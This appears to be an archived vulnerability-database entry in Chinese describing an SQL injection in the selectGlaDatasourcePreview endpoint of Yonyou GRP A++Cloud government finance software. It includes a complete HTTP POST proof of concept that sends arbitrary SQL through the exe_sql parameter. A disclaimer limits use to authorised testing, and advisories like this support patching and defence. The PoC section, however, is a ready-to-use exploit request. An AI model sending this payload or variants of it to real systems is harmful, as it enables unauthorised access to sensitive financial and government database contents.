---
title: 用友GRP A++Cloud 政府财务云 /selectGlaDatasourcePreview SQL 注入漏洞
cve: ''
severity: 中危
type: SQL注入,HW-2024
vendor: 用友
product: 用友GRP A Cloud
published: '2024-07-30'
poc: Public
language: http
source: https://gobysec.net/updates#yonyou-U8-Cloud
biupoc_url: https://poc.biu.life/ti/wr3Q_NZyGhpmvcwYHAoZSgvT203GvF0w2xdh72h0KJbF-gXc4mVBLE3B8X_iJWfOXhuKhvOo2l4vcX7zyweRDI7sylzy3DWUpsmx9ourx5cZaAf2RskOS_CA99LPvmZ23clscTfvchu6MQ
references:
- https://gobysec.net/updates#yonyou-U8-Cloud
---

# 用友GRP A++Cloud 政府财务云 /selectGlaDatasourcePreview SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wr3Q_NZyGhpmvcwYHAoZSgvT203GvF0w2xdh72h0KJbF-gXc4mVBLE3B8X_iJWfOXhuKhvOo2l4vcX7zyweRDI7sylzy3DWUpsmx9ourx5cZaAf2RskOS_CA99LPvmZ23clscTfvchu6MQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入,HW-2024
- **影响产品**：用友GRP A Cloud
- **收录日期**：2024-07-30
- **PoC 状态**：Public

## 描述

用友GRP A++Cloud 政府财务云报销产品是在新一代财务平台上的业务管理系统， 依托系统门户、 权限管理等公共资源， 报销管理围绕财务审核流程， 完成借款单填写、 报销单填写、 还款单填写、 预算控制、 财务审核、 自动生成记账凭证。通过报销系统可实现借款报销还款和业务审批不受任何时间、 地点的限制， 同时将费用支出与预算管理子系统关联， 实现实时预算控制。其接口selectGlaDatasourcePreview存在SQL注入漏洞，攻击者可通过该漏洞获取数据库敏感信息。

## PoC

```http
POST /gla/dataSource/selectGlaDatasourcePreview HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 72
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.0 Safari/537.36

exe_sql=SELECT%2011*11&pageNumber=1&pageSize=10&exe_param=11,1,11,1,11,1
```

独立文件：[`pocs/2024/2024_用友grp-a-cloud-政府财务云-selectgladatasourcepreview-sql-注入漏洞.http`](../../pocs/2024/2024_用友grp-a-cloud-政府财务云-selectgladatasourcepreview-sql-注入漏洞.http)


## 参考链接

- https://gobysec.net/updates#yonyou-U8-Cloud
